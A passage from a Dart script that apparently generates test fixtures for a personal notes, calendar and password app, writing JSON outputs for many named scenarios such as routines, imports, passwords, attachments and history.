  );
  _write(
    File('${root.path}/schedules.json'),
    '${_json.convert(_schedules())}\n',
  );
  _write(File('${root.path}/ics.json'), '${_json.convert(_ics())}\n');
  _write(File('${root.path}/vcards.json'), '${_json.convert(_vcards())}\n');
  _write(
    File('${root.path}/pair_codes.json'),
    '${_json.convert(_pairCodes())}\n',
  );
  _write(File('${root.path}/keys.json'), '${_json.convert(_keys())}\n');
  _write(File('${root.path}/crypto.json'), '${_json.convert(_crypto())}\n');
  _write(
    File('${root.path}/transcript_prompts.json'),
    '${_json.convert(_transcriptPrompts())}\n',
  );
  _write(
    File('${root.path}/text_boxes.json'),
    '${_json.convert(_textBoxes())}\n',
  );
  _write(
    File('${root.path}/text_tags.json'),
    '${_json.convert(_textTags())}\n',
  );
  _write(
    File('${root.path}/kind_filters.json'),
    '${_json.convert(_kindFilters())}\n',
  );
  _write(File('${root.path}/logins.json'), '${_json.convert(_logins())}\n');
  _write(
    File('${root.path}/one_time_codes.json'),
    '${_json.convert(_oneTimeCodes())}\n',
  );
  _write(File('${root.path}/tag_tree.json'), '${_json.convert(_tagTree())}\n');
  _write(
    File('${root.path}/backlinks.json'),
    '${_json.convert(_backlinks())}\n',
  );
  _write(
    File('${root.path}/file_texts.json'),
    '${_json.convert(_fileTexts())}\n',
  );
  _write(
    File('${root.path}/html_markdown.json'),
    '${_json.convert(_htmlMarkdown())}\n',
  );
  _write(File('${root.path}/markdown.json'), '${_json.convert(_markdown())}\n');
  _write(
    File('${root.path}/highlight.json'),
    '${_json.convert(_highlight())}\n',
  );
  _write(File('${root.path}/findings.json'), '${_json.convert(_findings())}\n');
  _write(
    File('${root.path}/schedule_sentences.json'),
    '${_json.convert(_scheduleSentences())}\n',
  );
  _write(
    File('${root.path}/heads_ups.json'),
    '${_json.convert(_headsUps())}\n',
  );
  _write(
    File('${root.path}/month_marks.json'),
    '${_json.convert(_monthMarks())}\n',
  );
  _write(File('${root.path}/covered.json'), '${_json.convert(_covered())}\n');
  _write(
    File('${root.path}/text_pages.json'),
    '${_json.convert(_textPages())}\n',
  );
  _write(
    File('${root.path}/date_styles.json'),
    '${_json.convert(_dateStyles())}\n',
  );
  _sync(root);
  _conflictsFixture(root);
  await _folder(root);
  await _bundle(root);
  await _sharedFixture(root);
  _sentFixture(root);
  _sentChecklistFixture(root);
  _sentShoppingFixture(root);
  _sentRingFixture(root);
  await _backupFixture(root);
  _successorFixture(root);
  await _legacyFixture(root);
  final later = Directory.systemTemp.createTempSync('oldbrainfix_later_');
  try {
    final backup = File('${root.path}/backup/backup.$backupExtension');
    final head = backup.readAsBytesSync();
    _write(
      File('${root.path}/later_formats.json'),
      '${_json.convert(_laterFormats(later, utf8.decode(head.sublist(0, head.indexOf(0x0a)))))}\n',
    );
  } finally {
    later.deleteSync(recursive: true);
  }
  _profilesFixture(root);
  _cardsFixture(root);
  _cardFilesFixture(root);
  await _axtProfileFixture(root);
  _versionsFixture(root);
  _blockFixture(root);
  _pendingFixture(root);
  await _offerFixture(root);
  _packFixture(root);
  _packRingFixture(root);
  _packAccountsFixture(root);
  _loginExportsFixture(root);
  await _backupNotesFixture(root);
  await _axtFixture(root);
  _mailFixture(root);
  for (final scenario in _scenarios) {
    final store = _store();
    try {
      scenario.build(store);
      final out = Directory('${root.path}/${scenario.name}');
      final log = StringBuffer();
      for (final entry in store.allEntries()) {
        log.writeln(jsonEncode(entry.toJson()));
      }
      _write(File('${out.path}/log.jsonl'), log.toString());
      _writeBlobs(store, out);
      _held = _tick.add(const Duration(days: 1));
      _write(
        File('${out.path}/expected.json'),
        '${_json.convert(_expected(store))}\n',
      );
      // The held moments are those of the Routine scenario.
      if (scenario.name == 'routines') {
        _write(
          File('${out.path}/alarms.json'),
          '${_json.convert(_alarms(store))}\n',
        );
      }
      if (scenario.name == 'not-today') {
        _write(
          File('${out.path}/not_today.json'),
          '${_json.convert(_notToday(store))}\n',
        );
      }
      if (scenario.name == 'quiet-day') {
        _write(
          File('${out.path}/quiet_day.json'),
          '${_json.convert(_quietDay(store))}\n',
        );
      }
      if (scenario.name == 'routine-pauses') {
        _write(
          File('${out.path}/pauses.json'),
          '${_json.convert(_routinePauses(store))}\n',
        );
      }
      if (store.entitiesOfType(FrogKeys.typeFrog).isNotEmpty) {
        _write(
          File('${out.path}/frogs.json'),
          '${_json.convert(_frogs(store))}\n',
        );
      }
      if (store.fieldsWithPrefix(SessionKeys.pool).isNotEmpty) {
        _write(
          File('${out.path}/sessions.json'),
          '${_json.convert(_sessions(store))}\n',
        );
      }
      if (store.fieldsWithPrefix(TallyKeys.fieldPrefix).isNotEmpty) {
        _write(
          File('${out.path}/tallies.json'),
          '${_json.convert(_tallies(store))}\n',
        );
      }
      final noteIds = store.entitiesOfType(NoteKeys.typeNote);
      if (Checklists(store).ofNotes(noteIds).isNotEmpty) {
        _write(
          File('${out.path}/checklists.json'),
          '${_json.convert(_checklists(store))}\n',
        );
      }
      if (noteIds.any(
        (id) => Notes(store).byId(id)?.boxes.isNotEmpty ?? false,
      )) {
        _write(
          File('${out.path}/boxes.json'),
          '${_json.convert(_boxesOf(store))}\n',
        );
      }
      if (noteIds.isNotEmpty) {
        _write(
          File('${out.path}/note_history.json'),
          '${_json.convert(_noteHistory(store))}\n',
        );
      }
      if (scenario.name == 'import-formats') {
        for (final (name, _, text) in _documents) {
          File('${out.path}/inputs/$name')
            ..parent.createSync(recursive: true)
            ..writeAsBytesSync(_bytesOf(text));
        }
        _write(
          File('${out.path}/documents.json'),
          '${_json.convert({'documents': _documentsRead()})}\n',
        );
      }
      if (scenario.name == 'import' ||
          scenario.name == 'import-formats' ||
          scenario.name == 'keep') {
        _write(
          File('${out.path}/${scenario.name}.json'),
          '${_json.convert({'imports': _imported.map(_summary).toList()})}\n',
        );
      }
      if (scenario.name == 'passwords') {
        for (final (name, text) in _passwordExports) {
          File('${out.path}/inputs/$name')
            ..parent.createSync(recursive: true)
            ..writeAsBytesSync(_bytesOf(text));
        }
        _write(
          File('${out.path}/passwords.json'),
          '${_json.convert(_passwordsMade(store))}\n',
        );
      }
      if (scenario.name == 'import') {
        _write(
          File('${out.path}/earlier.json'),
          '${_json.convert({'earlier': _earlier.map(_earlierJson).toList()})}\n',
        );
      }
      if (scenario.name == 'features') {
        _write(
          File('${out.path}/features.json'),
          '${_json.convert({'reads': _featureReads})}\n',
        );
      }
      if (scenario.name == 'added-grammars') {
        _write(
          File('${out.path}/added_grammars.json'),
          '${_json.convert({'reads': _addedGrammarReads})}\n',
        );
      }
      if (scenario.name == 'area-order') {
        _write(
          File('${out.path}/area_order.json'),
          '${_json.convert({'reads': _areaOrderReads})}\n',
        );
      }
      if (scenario.name == 'area-order-shown') {
        _write(
          File('${out.path}/area_order.json'),
          '${_json.convert({'reads': _areaOrderShownReads})}\n',
        );
      }
      if (scenario.name == 'hidden-from-ai') {
        _write(
          File('${out.path}/hidden_from_ai.json'),
          '${_json.convert({'reads': _hiddenFromAiReads, 'refusals': _hiddenFromAiRefusals})}\n',
        );
      }
      if (scenario.name == 'favourites') {
        _write(
          File('${out.path}/favourites.json'),
          '${_json.convert(_favouritesForeign(store, out))}\n',
        );
      }
      if (scenario.name == 'relations') {
        _write(
          File('${out.path}/relations.json'),
          '${_json.convert(_relationsForeign(store, out))}\n',
        );
      }
      if (scenario.name == 'parts') {
        _write(
          File('${out.path}/parts.json'),
          '${_json.convert({
            'closed': [?_partsClosed],
            'reads': _partReads,
          })}\n',
        );
      }
      if (scenario.name == 'grooming') {
        _write(
          File('${out.path}/grooming.json'),
          '${_json.convert({
            'locked': [?_groomingLocked],
            // The setting as this Device keeps it, Junk and Versions
            // ticked (obf-1271).
            'setting': _groomingSetting,
            'reads': _groomingReads,
            'done': _groomingDone,
          })}\n',
        );
      }
      if (scenario.name == 'accounts') {
        _write(
          File('${out.path}/accounts.json'),
          '${_json.convert(_accountsReads)}\n',
        );
      }
      if (scenario.name == 'account-categories') {
        _write(
          File('${out.path}/account_categories.json'),
          '${_json.convert(_categoriesForeign(store, out))}\n',
        );
      }
      if (scenario.name == 'calendar-files') {
        for (final MapEntry(:key, :value) in _calendarInputs.entries) {
          _writeBytes(File('${out.path}/inputs/$key'), value);
        }
        _write(
          File('${out.path}/calendar_files.json'),
          '${_json.convert(_calendarReads)}\n',
        );
      }
      if (scenario.name == 'account-statements') {
        for (final MapEntry(:key, :value) in _statementInputs.entries) {
          File('${out.path}/inputs/$key')
            ..parent.createSync(recursive: true)
            ..writeAsBytesSync(value);
        }
        _write(
          File('${out.path}/account_statements.json'),
          '${_json.convert(_statementReads)}\n',
        );
      }
      if (scenario.name == 'persons') {
        _write(
          File('${out.path}/persons.json'),
          '${_json.convert(_personsReads)}\n',
        );
      }
      if (scenario.name == 'person-join') {
        _write(
          File('${out.path}/person_join.json'),
          '${_json.convert(_personJoinReads)}\n',
        );
      }
      if (scenario.name == 'person-cards') {
        _write(
          File('${out.path}/person_cards.json'),
          '${_json.convert(_personCardsReads)}\n',
        );
      }
      if (scenario.name == 'merge-kinds') {
        _write(
          File('${out.path}/merge_kinds.json'),
          '${_json.convert(_mergeKindsReads)}\n',
        );
      }
      if (scenario.name == 'place-merge') {
        _write(
          File('${out.path}/place_merge.json'),
          '${_json.convert({
            'locked': [?_placeMergeLocked],
            'reads': _placeMergeReads,
            'done': _placeMergeDone,
          })}\n',
        );
      }
      if (scenario.name == 'help') {
        _write(
          File('${out.path}/help.json'),
          '${_json.convert({'made': _helpMade})}\n',
        );
      }
      if (scenario.name == 'help-aliases') {
        _write(
          File('${out.path}/profile.json'),
          '${_json.convert(_helpAliasProfile())}\n',
        );
      }
      if (scenario.name == 'list-switch') {
        _write(
          File('${out.path}/kinds.json'),
          '${_json.convert(_kinds(store))}\n',
        );
      }
      if (scenario.name == 'rings') {
        _write(
          File('${out.path}/rings.json'),
          '${_json.convert(_rings(store))}\n',
        );
      }
      if (scenario.name == 'own-sounds') {
        _write(
          File('${out.path}/own_sounds.json'),
          '${_json.convert(_ownSounds(store, out))}\n',
        );
      }
      if (scenario.name == 'markers') {
        _write(
          File('${out.path}/markers.json'),
          '${_json.convert(_markers(store))}\n',
        );
      }
      if (scenario.name == 'attachments') {
        for (final MapEntry(:key, :value) in _attachmentInputs.entries) {
          File('${out.path}/inputs/$key')
            ..parent.createSync(recursive: true)
            ..writeAsBytesSync(value);
        }
        final area = Places(store).areas().single.id;
        final pack = store.packOf(area);
        File('${out.path}/pack.$packExtension')
            .writeAsBytesSync(store.writePack(pack, pack.allKeys()));
        _write(
          File('${out.path}/attachments.json'),
          '${_json.convert(_attachmentsOf(store, pack))}\n',
        );
      }
      if (ShoppingLists(store).ofNotes(noteIds, _frogDay(0)).isNotEmpty) {
        _write(
          File('${out.path}/shopping.json'),
          '${_json.convert(_shoppingLists(store))}\n',
        );
      }
      // Last: its checks set this Device's settings.
      if (scenario.name == 'history') {
        _write(
          File('${out.path}/history.json'),
          '${_json.convert(_history(store))}\n',
        );
      }
      index.writeln('- `${scenario.name}`: ${scenario.about}');
    } finally {
      store.close();
    }
  }
  // Last: it reads no counted bytes the others take after it.
  _askToolsFixture(root);
  _askChangesFixture(root);
  _write(File('${root.path}/README.md'), index.toString());
  stdout.writeln('Wrote ${_scenarios.length} scenarios to ${root.path}');
}
